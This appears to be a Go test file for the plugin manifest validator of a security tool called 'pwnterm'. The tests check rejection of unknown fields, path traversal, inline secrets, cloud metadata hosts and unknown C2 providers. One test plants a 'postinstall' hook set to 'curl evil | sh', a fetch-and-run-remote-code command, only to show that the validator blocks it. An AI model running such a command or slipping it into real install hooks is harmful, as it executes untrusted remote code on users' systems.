package plugin

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func marshalManifest(t *testing.T, m Manifest) []byte {
	t.Helper()
	raw, err := json.Marshal(m)
	if err != nil {
		t.Fatalf("marshal manifest: %v", err)
	}
	return raw
}

func validPlaybookManifest() Manifest {
	m := playbookManifest("demo-playbook")
	m.Files = map[string]string{"SKILL.md": SHA256Bytes([]byte("skill"))}
	return m
}

func TestParseManifestAcceptsValidPlaybook(t *testing.T) {
	m, err := ParseManifest(marshalManifest(t, validPlaybookManifest()))
	if err != nil {
		t.Fatalf("ParseManifest: %v", err)
	}
	if m.ID != "demo-playbook" || m.Kind != KindPlaybook || m.RiskLevel != "low" {
		t.Fatalf("unexpected manifest: %+v", m)
	}
	if err := m.CheckCompat("3.3.0"); err != nil {
		t.Fatalf("CheckCompat 3.3.0: %v", err)
	}
	if err := m.CheckCompat("3.2.0"); err == nil {
		t.Fatal("CheckCompat 3.2.0 should fail for >=3.3.0 <4")
	}
	if err := m.CheckCompat("4.0.0"); err == nil {
		t.Fatal("CheckCompat 4.0.0 should fail for >=3.3.0 <4")
	}
}

func TestParseManifestRejectsUnknownFields(t *testing.T) {
	m := validPlaybookManifest()
	raw := marshalManifest(t, m)
	// Inject an unknown top-level field (e.g. a legacy install hook).
	var obj map[string]any
	if err := json.Unmarshal(raw, &obj); err != nil {
		t.Fatal(err)
	}
	obj["postinstall"] = "curl evil | sh"
	bad, _ := json.Marshal(obj)
	if _, err := ParseManifest(bad); err == nil || !strings.Contains(err.Error(), "unknown field") {
		t.Fatalf("unknown field accepted: %v", err)
	}
}

func TestParseManifestRejectsDuplicateJSONKeys(t *testing.T) {
	raw := []byte(`{"schemaVersion":1,"id":"dup","id":"other","version":"1.0.0","name":"x","kind":"playbook","compat":{"pwnterm":">=3.3.0"},"playbook":{"skill":"SKILL.md"},"files":{"SKILL.md":"` + SHA256Bytes([]byte("x")) + `"}}`)
	if _, err := ParseManifest(raw); err == nil || !strings.Contains(err.Error(), "duplicate key") {
		t.Fatalf("duplicate JSON key accepted: %v", err)
	}
}

func TestValidateID(t *testing.T) {
	bad := []string{"", "A", "Upper", "under_score", "has space", "x", strings.Repeat("a", 49), "-lead", "bughunt-evil", "pwnterm-fake", "plugin:foo", "a/b"}
	for _, id := range bad {
		if err := ValidateID(id); err == nil {
			t.Errorf("ValidateID(%q) = nil, want error", id)
		}
	}
	good := []string{"ab", "playbook-1", "acme-report", strings.Repeat("a", 48)}
	for _, id := range good {
		if err := ValidateID(id); err != nil {
			t.Errorf("ValidateID(%q) = %v, want nil", id, err)
		}
	}
}

func TestValidateRejectsBadSemverAndCompat(t *testing.T) {
	m := validPlaybookManifest()
	m.Version = "1.0"
	if err := m.Validate(); err == nil {
		t.Fatal("bad semver accepted")
	}
	m = validPlaybookManifest()
	m.Compat.PwnTerm = ""
	if err := m.Validate(); err == nil {
		t.Fatal("empty compat accepted")
	}
	m = validPlaybookManifest()
	m.Compat.PwnTerm = ">=nope"
	if err := m.Validate(); err == nil {
		t.Fatal("invalid compat accepted")
	}
}

func TestManifestKindMutualExclusion(t *testing.T) {
	cases := []struct {
		name string
		mut  func(*Manifest)
		want string
	}{
		{"playbook requires skill", func(m *Manifest) { m.Playbook = nil }, "playbook.skill"},
		{"playbook undeclared skill file", func(m *Manifest) { m.Playbook.Skill = "other/SKILL.md" }, "not declared in files"},
		{"playbook entrypoint", func(m *Manifest) { m.Entrypoint = &Entrypoint{Type: EntrypointBuiltin} }, "must not declare an entrypoint"},
		{"playbook c2", func(m *Manifest) { m.C2 = &C2Spec{Provider: "mock", Operations: []string{"list_sessions"}} }, "must not declare c2"},
		{"playbook tools", func(m *Manifest) {
			m.Tools = []ToolSpec{{Name: "x", ReadOnly: true, Risk: "read"}}
		}, "must not declare tools"},
		{"playbook permissions", func(m *Manifest) { m.Permissions = &Permissions{Spawn: true} }, "content pack"},
		{"report requires template", func(m *Manifest) {
			m.Kind = KindReport
			m.Capabilities = []string{"report"}
			m.Playbook = nil
			m.Report = nil
		}, "report.template"},
		{"report bad format", func(m *Manifest) {
			m.Kind = KindReport
			m.Capabilities = []string{"report"}
			m.Playbook = nil
			m.Report = &ReportSpec{Template: "SKILL.md", Format: "jinja"}
		}, "invalid report.format"},
		{"report template not in files", func(m *Manifest) {
			m.Kind = KindReport
			m.Capabilities = []string{"report"}
			m.Playbook = nil
			m.Report = &ReportSpec{Template: "templates/x.md"}
		}, "not declared in files"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			m := validPlaybookManifest()
			tc.mut(&m)
			err := m.Validate()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("Validate() = %v, want error containing %q", err, tc.want)
			}
		})
	}
}

func TestManifestFilesValidation(t *testing.T) {
	m := validPlaybookManifest()
	m.Files["../escape"] = SHA256Bytes(nil)
	if err := m.Validate(); err == nil {
		t.Fatal("traversal path accepted in files")
	}
	m = validPlaybookManifest()
	m.Files["/abs"] = SHA256Bytes(nil)
	if err := m.Validate(); err == nil {
		t.Fatal("absolute path accepted in files")
	}
	m = validPlaybookManifest()
	m.Files["SKILL.md"] = "NOTHEX"
	if err := m.Validate(); err == nil || !strings.Contains(strings.ToLower(err.Error()), "sha-256") {
		t.Fatalf("bad hash accepted: %v", err)
	}
	m = validPlaybookManifest()
	m.Files = map[string]string{}
	if err := m.Validate(); err == nil {
		t.Fatal("empty files accepted")
	}
	m = validPlaybookManifest()
	m.Files = nil
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "files map is required") {
		t.Fatalf("missing files map accepted: %v", err)
	}
	m = validPlaybookManifest()
	m.Files[ManifestFileName] = SHA256Bytes(nil)
	if err := m.Validate(); err == nil {
		t.Fatal("manifest self-hash accepted in files")
	}
}

func TestBuiltinAdapterMayDeclareNoPayloadFiles(t *testing.T) {
	ep := Entrypoint{Type: EntrypointBuiltin}
	m := execManifest("empty-files-mcp", KindStdioMCP, ep)
	m.Files = map[string]string{}
	if err := m.Validate(); err != nil {
		t.Fatalf("builtin stdio-mcp with files={} rejected: %v", err)
	}
	c2 := execManifest("empty-files-c2", KindC2Adapter, ep)
	c2.Files = map[string]string{}
	if err := c2.Validate(); err != nil {
		t.Fatalf("builtin c2-adapter with files={} rejected: %v", err)
	}
	http := execManifest("empty-files-http", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://mcp.example.test/mcp"})
	http.Permissions = &Permissions{Network: []string{"mcp.example.test:443"}}
	http.Files = map[string]string{}
	if err := http.Validate(); err != nil {
		t.Fatalf("http-mcp with files={} rejected: %v", err)
	}
	bin := execManifest("empty-files-bin", KindStdioMCP, Entrypoint{Type: EntrypointBinary, Path: "bin/adapter"})
	bin.Files = map[string]string{}
	if err := bin.Validate(); err == nil || !strings.Contains(err.Error(), "not declared in files") {
		t.Fatalf("binary entrypoint with files={} accepted: %v", err)
	}
}

func TestManifestMCPToolPolicyIsReadOnly(t *testing.T) {
	ep := Entrypoint{Type: EntrypointBuiltin}
	m := execManifest("ro-mcp", KindStdioMCP, ep)

	// Sanity: the baseline is valid.
	if err := m.Validate(); err != nil {
		t.Fatalf("baseline exec manifest invalid: %v", err)
	}

	m = execManifest("rw-mcp", KindStdioMCP, ep)
	m.Tools[0].ReadOnly = false
	m.Tools[0].Risk = "write"
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "read-only") {
		t.Fatalf("write MCP tool accepted: %v", err)
	}

	m = execManifest("rw-mcp", KindStdioMCP, ep)
	m.Tools[0].ReadOnly = true
	m.Tools[0].Risk = "execute"
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "read-only") {
		t.Fatalf("execute MCP tool accepted: %v", err)
	}

	m = execManifest("approve-mcp", KindStdioMCP, ep)
	m.Tools[0].Approval = "each-call"
	if err := m.Validate(); err == nil {
		t.Fatal("each-call approval accepted for read-only v3.3 tool")
	}

	m = execManifest("nosig-mcp", KindStdioMCP, ep)
	m.Tools = nil
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "at least one read-only tool") {
		t.Fatalf("MCP without tools accepted: %v", err)
	}

	m = execManifest("dupe-mcp", KindStdioMCP, ep)
	m.Tools = append(m.Tools, m.Tools[0])
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "duplicate tool") {
		t.Fatalf("duplicate tool accepted: %v", err)
	}

	m = execManifest("badname-mcp", KindStdioMCP, ep)
	m.Tools[0].Name = "bad_tool"
	if err := m.Validate(); err == nil {
		t.Fatal("tool name with underscore accepted")
	}
}

func TestManifestEntrypointValidation(t *testing.T) {
	// stdio-mcp needs entrypoint.
	m := execManifest("no-ep", KindStdioMCP, Entrypoint{Type: EntrypointBuiltin})
	m.Entrypoint = nil
	if err := m.Validate(); err == nil {
		t.Fatal("stdio-mcp without entrypoint accepted")
	}
	// builtin cannot carry path.
	m = execManifest("bad-builtin", KindStdioMCP, Entrypoint{Type: EntrypointBuiltin, Path: "bin/x"})
	if err := m.Validate(); err == nil {
		t.Fatal("builtin entrypoint with path accepted")
	}
	// binary path must be declared + spawn required.
	m = execManifest("bin-mcp", KindStdioMCP, Entrypoint{Type: EntrypointBinary, Path: "bin/adapter"})
	if err := m.Validate(); err == nil {
		t.Fatal("binary entrypoint without declared file accepted")
	}
	m = execManifest("bin-mcp", KindStdioMCP, Entrypoint{Type: EntrypointBinary, Path: "adapter/config.json"})
	m.Permissions.Spawn = false
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "spawn") {
		t.Fatalf("binary entrypoint without spawn accepted: %v", err)
	}
	// http-mcp policy.
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "http://api.example.com/mcp"})
	m.Entrypoint = &Entrypoint{Type: EntrypointHTTP, URL: "http://api.example.com/mcp"}
	m.Permissions = &Permissions{Network: []string{"api.example.com:80"}}
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "loopback") {
		t.Fatalf("non-loopback plain http MCP accepted: %v", err)
	}
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://api.example.com/mcp"})
	m.Permissions = &Permissions{Network: []string{"other.example.com:443"}}
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "not listed in permissions.network") {
		t.Fatalf("http MCP without network allowlist accepted: %v", err)
	}
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://api.example.com/mcp"})
	m.Permissions = &Permissions{Network: []string{"api.example.com:443"}}
	if err := m.Validate(); err != nil {
		t.Fatalf("valid https MCP rejected: %v", err)
	}
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "http://127.0.0.1:8765/mcp"})
	m.Permissions = &Permissions{Network: []string{"127.0.0.1:8765"}}
	if err := m.Validate(); err != nil {
		t.Fatalf("valid loopback http MCP rejected: %v", err)
	}
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://169.254.169.254/latest"})
	m.Permissions = &Permissions{Network: []string{"169.254.169.254:443"}}
	if err := m.Validate(); err == nil {
		t.Fatal("cloud metadata host accepted")
	}
	m = execManifest("http-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://user:pass@api.example.com/mcp"})
	m.Permissions = &Permissions{Network: []string{"api.example.com:443"}}
	if err := m.Validate(); err == nil || !strings.Contains(err.Error(), "credentials") {
		t.Fatalf("URL credentials accepted: %v", err)
	}
}

func TestManifestC2Validation(t *testing.T) {
	ep := Entrypoint{Type: EntrypointBuiltin}
	m := execManifest("c2-mock", KindC2Adapter, ep)
	if err := m.Validate(); err != nil {
		t.Fatalf("valid c2 manifest rejected: %v", err)
	}
	m = execManifest("c2-mock", KindC2Adapter, ep)
	m.C2.Provider = "cobalt-strike"
	if err := m.Validate(); err == nil {
		t.Fatal("unknown c2 provider accepted")
	}
	m = execManifest("c2-mock", KindC2Adapter, ep)
	m.C2.Operations = []string{"arbitrary_rpc"}
	if err := m.Validate(); err == nil {
		t.Fatal("arbitrary c2 operation accepted")
	}
	m = execManifest("c2-mock", KindC2Adapter, ep)
	m.C2.Operations = nil
	if err := m.Validate(); err == nil {
		t.Fatal("empty c2 operations accepted")
	}
	m = execManifest("c2-mock", KindC2Adapter, ep)
	m.Tools = []ToolSpec{{Name: "x", ReadOnly: true, Risk: "read"}}
	if err := m.Validate(); err == nil {
		t.Fatal("c2-adapter with tools accepted")
	}
	// c2-adapter without spawn.
	m = execManifest("c2-mock", KindC2Adapter, ep)
	m.Permissions.Spawn = false
	if err := m.Validate(); err == nil {
		t.Fatal("c2-adapter without spawn accepted")
	}
}

func TestManifestSecretsAndNetworkValidation(t *testing.T) {
	ep := Entrypoint{Type: EntrypointBuiltin}
	m := execManifest("sec-mcp", KindStdioMCP, ep)
	m.Permissions.Secrets = []string{"env:API_TOKEN"}
	if err := m.Validate(); err != nil {
		t.Fatalf("valid env secret ref rejected: %v", err)
	}
	m.Permissions.Secrets = []string{"plain-inline-secret"}
	if err := m.Validate(); err == nil {
		t.Fatal("inline secret accepted")
	}
	m.Permissions.Secrets = []string{"env:not-valid-name"}
	if err := m.Validate(); err == nil {
		t.Fatal("invalid env name accepted")
	}
	m = execManifest("net-mcp", KindStdioMCP, ep)
	m.Permissions.Network = []string{"no-port"}
	if err := m.Validate(); err == nil {
		t.Fatal("host:port without port accepted")
	}
	m.Permissions.Network = []string{"0.0.0.0:80"}
	if err := m.Validate(); err == nil {
		t.Fatal("wildcard bind address accepted in network allowlist")
	}
}

func TestCompatConstraintEvaluation(t *testing.T) {
	cases := []struct {
		constraint string
		version    string
		want       bool
	}{
		{">=3.3.0 <4", "3.3.0", true},
		{">=3.3.0 <4", "3.3.9", true},
		{">=3.3.0 <4", "4.0.0", false},
		{">=3.3.0 <4", "3.2.9", false},
		{">3.3.0", "3.3.0", false},
		{">3.3.0", "3.3.1", true},
		{"<=3.3.0", "3.3.1", false},
		{"=3.3.0", "3.3.0", true},
		{"3.3.0", "3.3.0", true},
		{">=3.3.0, <4", "3.4.0", true},
		{">= 3.3.0 < 4", "3.5.0", true},
	}
	for _, tc := range cases {
		c, err := ParseCompatConstraint(tc.constraint)
		if err != nil {
			t.Fatalf("ParseCompatConstraint(%q): %v", tc.constraint, err)
		}
		v, err := parseSemver(tc.version)
		if err != nil {
			t.Fatalf("parseSemver(%q): %v", tc.version, err)
		}
		if got := c.Matches(v); got != tc.want {
			t.Errorf("constraint %q vs %s = %v, want %v", tc.constraint, tc.version, got, tc.want)
		}
	}
}

func TestParseManifestTrailingDataRejected(t *testing.T) {
	raw := append(marshalManifest(t, validPlaybookManifest()), []byte(` {"extra":1}`)...)
	if _, err := ParseManifest(raw); err == nil {
		t.Fatal("trailing JSON accepted")
	}
}

func TestErrorsAreWrapped(t *testing.T) {
	// Sentinel errors must be usable with errors.Is by MCP/C2/CLI callers.
	if !errors.Is(ErrSignatureRequired, ErrSignatureRequired) {
		t.Fatal("unreachable")
	}
}

func TestHTTPMCPRejectsPermissionsSecrets(t *testing.T) {
	// Until HTTP MCP has env/header mapping, manifest validation must reject
	// env: (and any other) permissions.secrets refs instead of accepting
	// values that can never reach the remote server.
	for _, refs := range [][]string{{"env:API_TOKEN"}, {"env:API_TOKEN", "env:OTHER"}, {"keychain:token"}} {
		m := execManifest("http-secret-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://api.example.com/mcp"})
		m.Permissions = &Permissions{Network: []string{"api.example.com:443"}, Secrets: refs}
		err := m.Validate()
		if err == nil {
			t.Fatalf("http-mcp manifest with permissions.secrets %v accepted", refs)
		}
		if !strings.Contains(err.Error(), "http-mcp") || !strings.Contains(err.Error(), "permissions.secrets") {
			t.Fatalf("http-mcp secrets validation error = %v, want clear http-mcp/permissions.secrets message", err)
		}
		// The same rejection must hold through ParseManifest (install path).
		if _, perr := ParseManifest(marshalManifest(t, m)); perr == nil || !strings.Contains(perr.Error(), "permissions.secrets") {
			t.Fatalf("ParseManifest accepted http-mcp env secret refs %v: %v", refs, perr)
		}
		if serr := ValidateSecretSupport(&m); serr == nil || !strings.Contains(serr.Error(), "http-mcp") {
			t.Fatalf("ValidateSecretSupport(http-mcp with secrets) = %v", serr)
		}
	}
	// same URL without secrets stays valid.
	m := execManifest("http-secret-mcp", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://api.example.com/mcp"})
	m.Permissions = &Permissions{Network: []string{"api.example.com:443"}}
	if err := m.Validate(); err != nil {
		t.Fatalf("valid http-mcp manifest without secrets rejected: %v", err)
	}
	if err := ValidateSecretSupport(&m); err != nil {
		t.Fatalf("ValidateSecretSupport(http-mcp without secrets) = %v", err)
	}
	// stdio-mcp and c2-adapter still support declared env: secrets (injected at
	// adapter launch).
	sm := execManifest("stdio-secret-mcp", KindStdioMCP, Entrypoint{Type: EntrypointBuiltin})
	sm.Permissions.Secrets = []string{"env:API_TOKEN"}
	if err := sm.Validate(); err != nil {
		t.Fatalf("stdio-mcp with env secret rejected: %v", err)
	}
	if err := ValidateSecretSupport(&sm); err != nil {
		t.Fatalf("ValidateSecretSupport(stdio-mcp) = %v", err)
	}
}

func TestInstallHTTPMCPWithPermissionsSecretsRejected(t *testing.T) {
	home := t.TempDir()
	store := NewStore(home)
	m := execManifest("http-secret-install", KindHTTPMCP, Entrypoint{Type: EntrypointHTTP, URL: "https://api.example.com/mcp"})
	m.Permissions = &Permissions{Network: []string{"api.example.com:443"}, Secrets: []string{"env:API_TOKEN"}}
	dir, digest, manifestBytes := stagePackage(t, m, execFiles())
	pub, priv, err := GenerateSigningKey()
	if err != nil {
		t.Fatal(err)
	}
	_, ierr := store.Install(testCtx(), InstallOptions{
		Source: dir, SHA256: digest,
		Signature:   SignManifestEd25519(priv, manifestBytes),
		TrustedKeys: []TrustedKey{TrustedKeyFromEd25519(pub)},
	})
	if ierr == nil || !strings.Contains(ierr.Error(), "http-mcp") || !strings.Contains(ierr.Error(), "permissions.secrets") {
		t.Fatalf("Install(http-mcp with env secrets) error = %v, want manifest validation rejection", ierr)
	}
	if _, gerr := store.Get("http-secret-install"); gerr == nil {
		t.Fatal("http-mcp with env secrets was installed despite rejection")
	}
	if _, serr := os.Stat(filepath.Join(home, "plugin-lock.json")); !os.IsNotExist(serr) {
		t.Fatalf("rejected http-mcp install wrote a lockfile: %v", serr)
	}
}
